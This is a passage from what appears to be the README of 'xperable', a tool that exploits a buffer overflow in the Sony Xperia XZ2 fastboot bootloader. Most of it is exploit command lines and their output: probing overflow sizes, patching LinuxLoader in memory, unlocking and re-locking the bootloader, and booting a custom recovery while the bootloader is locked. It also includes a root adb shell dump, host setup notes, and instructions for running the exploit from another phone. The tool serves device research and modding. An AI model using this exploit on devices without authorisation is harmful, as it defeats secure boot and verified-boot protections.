With the above ``-5`` done succesfully bootloader can be unlocked (aka Y)
or re-locked (aka X) in the following way:

::

  $ ./xperable -c "oem unlock Y" -1 -c reboot -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'oem unlock Y'
  Device already unlocked
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot'

With XZ2 already unlocked the default exploit setup no longer works, it seems
memory layout is randomized differently. So we need to find new hit offset
range if we like to re-lock bootloader back.

::

  $ ./xperable -B -U -s 0xfff000 -0
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test0 size = 0x00fff000, offset = 0x002a7000, cmd = 'download:00000010'
    00000000-002a6ffc: [ 00 00 40 94 ]
    002a7000-00ffeffc: [ 00 00 00 14 ]
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)

With fastboot hanging like above, the code execution is most likely confirmed.
Now try to find a working buffer overflow size with test case ``-3``.
Binary search may be used in order to narrow down the range.

::

  $ ./xperable -B -U -s 0xb00f90 -3
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test3 size = 0xb00f90, offset = 0x2a7000, cmd = 'download:00000010'
  [+] test3 not hit: response = ''

Not enough overflow size, try a bigger one next.

::

  $ ./xperable -B -U -s 0xc00f90 -3
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test3 size = 0xc00f90, offset = 0x2a7000, cmd = 'download:00000010'
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x01 len=0x0011 size=0x0011
  [!] fbusb_bufcmd send failed: reqsz=0x11 res=0xffffffff
  [!] test3 failed: response = ''

Resulted in reboot, so assuming code execution hit.
Binary search to narrow down the exploit hit range.

::

  $ ./xperable -B -U -s 0xb80f90 -3
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test3 size = 0xb80f90, offset = 0x2a7000, cmd = 'download:00000010'
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x01 len=0x0011 size=0x0011
  [!] fbusb_bufcmd send failed: reqsz=0x11 res=0xffffffff
  [!] test3 failed: response = ''

  $ ./xperable -B -U -s 0xb40f90 -3
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test3 size = 0xb40f90, offset = 0x2a7000, cmd = 'download:00000010'
  [+] test3 succeeded: distance = 0xb23c00, hit from 0x032274, base = 0x988b9000 (offset=0x2a7000 size=0xb40f90)

Getting a working attempt, try to re-lock bootloader back.
Reboot into fastboot after successful ``-3`` (force reset may be needed).

::

  $ ./xperable -B -U -s 0xb40f90 -5
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test5 size = 0xb40f90, offset = 0x2a7000, payloadsize = 0xfb000
  [+] Got LinuxLoader base addr 0x988bb000 (0x988ed278)
  [+] LinuxLoader @ 0x988bb000 patched successfully (usb buff @ 0x97d91000, distance = 0x00b2a000)

  $ ./xperable -l | grep -w 'BOOT\|XBOOT\|Build'
  [+] Print log buffer, logbuf_pos = 0x0000, length = 0x3437:
  S - QC_IMAGE_VERSION_STRING=BOOT.XF.2.0-00364-SDM845LZB-1
  UEFI Ver    : 5.0.180827.BOOT.XF.2.0-00364-SDM845LZB-1
  Build Info  : 64b Aug 27 2018 18:24:43
  Loader Build Info: Aug 27 2018 18:27:12
  XBOOT (1310-7079_X_Boot_SDM845_LA2.0_P_118)
  Fastboot Build Info: Aug 27 2018 18:27:10

  $ ./xperable -c "oem unlock X" -1 -c reboot -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'oem unlock X'
  Device already unlocked
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot'

While there is the "Device already unlocked" message, the exploit actually worked
and bootloader had been re-locked:

::

  $ ./xperable -A
  unlocked:no
  version-baseband:1311-7920_52.1.A.3.49
  version-bootloader:1310-7079_X_Boot_SDM845_LA2.0_P_118
  secure:yes
  product:H8266


Trying to boot twrp with locked xz2 fails most of the time so far as exploited
fastboot state seems not to be stable enough or there may be a bug or something
still missing that needs to be implemented, so this is still work in progress.
But there has been eventually one case in which twrp booted successfully.

.. raw:: html

   <details>
   <summary><a>two kernels exploit variant</a></summary>

.. code-block::

   $ ./xperable -v -v -V -V -B -U -x -x -x -5 -I boot_X-FLASH-ALL-B6B5.img -c twrp-akari.img -8
         {00000019->00000019:OK} 67 65 74 76 61 72 3a 76 65 72 73 69 6f 6e 2d 62 "getvar:version-bootloader"
         {00000040<-00000027:OK} 4f 4b 41 59 31 33 31 30 2d 37 30 37 39 5f 58 5f "OKAY1310-7079_X_Boot_SDM845_LA2.0_P_118"
   version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
   [.] Using p118 xperable target (offset = 0x2a7000, size = 0x400f90)
         {0000000e->0000000e:OK} 67 65 74 76 61 72 3a 75 6e 6b 6e 6f 77 6e       "getvar:unknown"
         {00000040<-0000001d:OK} 46 41 49 4c 47 65 74 56 61 72 20 56 61 72 69 61 "FAILGetVar Variable Not found"
   [.] Code boundary of LinuxLoader-p118.pe is 0x000fb000
   [+] Starting test5 size = 0x400f90, offset = 0x2a7000, payloadsize = 0xfb000
         {00400f90->00400f90:OK} 64 6f 77 6e 6c 6f 61 64 3a 30 30 30 66 62 30 31 "download:000fb010..............................................."
         {00000040<-0000000d:OK} 44 41 54 41 78 e2 8e 98 00 00 00 00 00          "DATAx........"
   [+] Got LinuxLoader base addr 0x988bc000 (0x988ee278)
         {000fb000->000fb000:OK} 4d 5a 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "MZ..........................................................X..."
         {00000040<-00000004:OK} 4f 4b 41 59                                     "OKAY"
         {00000008->00000008:OK} 66 6c 61 73 68 3a 66 62                         "flash:fb"
         {00000040<-00000017:OK} 46 41 49 4c 39 38 38 42 43 30 30 30 2f 39 38 34 "FAIL988BC000/984C5000.."
   [+] LinuxLoader @ 0x988bc000 patched successfully (usb buff @ 0x984c5000, distance = 0x003f7000)
   [+] Starting test8
   [.] Code boundary of LinuxLoader-p118.pe is 0x000fb000
   [+] LinuxLoader @ 0x988bc000 already patched for test8
         {00000011->00000011:OK} 64 6f 77 6e 6c 6f 61 64 3a 30 36 62 35 61 30 31 "download:06b5a010"
         {00000040<-0000000d:OK} 44 41 54 41 30 36 62 35 61 30 31 30 00          "DATA06b5a010."
         {01000000->01000000:OK} 41 4e 44 52 4f 49 44 21 47 ef e5 00 00 80 00 00 "ANDROID!G...................................G..................."
         {01000000->01000000:OK} 4d ae 7d 7f 8f 38 b9 18 72 7c 6e f9 3f 99 d8 3b "M.}..8..r|n.?..;yh-....`...:jm......C..W.......m......o.n......."
         {01000000->01000000:OK} 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "................................................................"
         {01000000->01000000:OK} 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "................................................................"
         {01000000->01000000:OK} 00 a0 b5 02 00 00 00 00 41 4e 44 52 4f 49 44 21 "........ANDROID!C.......8...........................<&]........."
         {01000000->01000000:OK} 8a 11 cf 16 ea 12 c1 d9 85 f2 ba f1 7a 65 51 7c "............zeQ|Z%*M7^.,.....hX....1j..0.W..'y;....Xu...A!N.T.^."
         {00b5a010->00b5a010:OK} 59 1f 61 6c 59 6f 33 62 20 57 62 8d 08 83 3e af "Y.alYo3b Wb...>.N...........zL..Zlsod..1.~..l..m..O....i..7.k.vk"
         {00000040<-00000004:OK} 4f 4b 41 59                                     "OKAY"
         {00000004->00000004:OK} 62 6f 6f 74                                     "boot"
         {00000040<-00000004:OK} 4f 4b 41 59                                     "OKAY"
   [+] test8 succeeded

.. raw:: html

   </details>

Although decryption did not work in this case, adb shell could be used.

.. raw:: html

   <details>
   <summary><a>adb shell</a></summary>

.. code-block::

  akari:/ # uname -a
  Linux localhost 4.9.186-perf+ #1 SMP PREEMPT Thu Oct 2 22:00:09 2025 aarch64

  akari:/ # cat /proc/cmdline
  rcupdate.rcu_expedited=1 androidboot.selinux=permissive androidboot.console=ttyMSM0 androidboot.hardware=qcom androidboot.usbcontroller=a600000.dwc3 lpm_levels.sleep_disabled=1 msm_rtb.filter=0x237 service_locator.enable=1 swiotlb=2048 ehci-hcd.park=3 androidboot.configfs=true loop.max_part=7 panic_on_err=1 msm_drm.dsi_display0=dsi_panel_cmd_display:config0 zram.backend=z3fold video=vfb:640x400,bpp=32,memsize=3072000 twrpfastboot=1 buildvariant=userdebug androidboot.verifiedbootstate=green androidboot.keymaster=1 dm="1 vroot none ro 1,0 8127088 verity 1 PARTUUID=c351ca12-1a0f-43aa-911e-99daf8ba5dcd PARTUUID=c351ca12-1a0f-43aa-911e-99daf8ba5dcd 4096 4096 1015886 1015886 sha1 a16d90654215feadb5413403b2f72f007bdea3c1 aee087a5be3b982978c923f566a94613496b417f2af592639bc80d141e34dfe7 10 restart_on_corruption ignore_zero_blocks use_fec_from_device PARTUUID=c351ca12-1a0f-43aa-911e-99daf8ba5dcd fec_roots 2 fec_blocks 1023887 fec_start 1023887" root=/dev/dm-0 androidboot.vbmeta.device=PARTUUID=6995d1b0-2855-4d80-9e2b-9a386e09bd5e androidboot.vbmeta.avb_version=1.0 androidboot.vbmeta.device_state=locked androidboot.vbmeta.hash_alg=sha256 androidboot.vbmeta.size=3456 androidboot.vbmeta.digest=1504743017b278b3371f673ed3653b5766a47d152a13475c8ac3794b91f67861 androidboot.vbmeta.invalidate_on_error=yes androidboot.veritymode=enforcing androidboot.bootdevice=1d84000.ufshc androidboot.baseband=sdm lcdid_adc=1310806 androidboot.slot_suffix=_b skip_initramfs rootwait ro init=/init  oemandroidboot.imei=xxxxxxxxxxxxxx oemandroidboot.security=1 oemandroidboot.securityflags=0x00000002

.. raw:: html

   </details>


Linux Host Setup
----------------

The exploit may need to use big usb transfers, like 16MB or more. This is most
likely not supported by default, so kernel of your linux distro may need to be
patched and recompiled in order to support allocation of big usb buffers.
Without the kernel patch errors like

::

  [!] libusb_bulk_transfer failed: Insufficient memory ep=0x01 len=0xfff800 size=0xfff800
  [!] fbusb_bufcmd send failed: reqsz=0xfff800 res=0xffffffff

may be shown from running the exploit.

There is ``misc/host-linux-kernel-x86-support-big-usb-transfers.patch``
included with this project for reference how to patch the kernel.

Following kernel command line option is needed in addition to enable
big usb transfers:

::

  usbcore.usbfs_memory_mb=0

Alternatively you may try ``-b maxsize`` command line option of the exploit
to use smaller transfer chunks, but it may cause the exploit to fail entirely.


Windows Host Setup
------------------

In order to use the exploit from Windows, you may need to install a fastboot
driver for your phone in order to access it in fastboot mode.

The usage is the same as with the examples from linux above, just make sure
to use double quotes for commands containing a space, like ``"oem unlock"``.


Usage from Another Phone
------------------------

It is possible to connect two android phones via USB-C adapter (and a powered
USB HUB) and run the exploit from a root shell on one phone in order to exploit
the other phone - just use the ``aarch64`` cross compiled build of the tool.
The root shell of the "host" phone may come from full root or even a temp root.
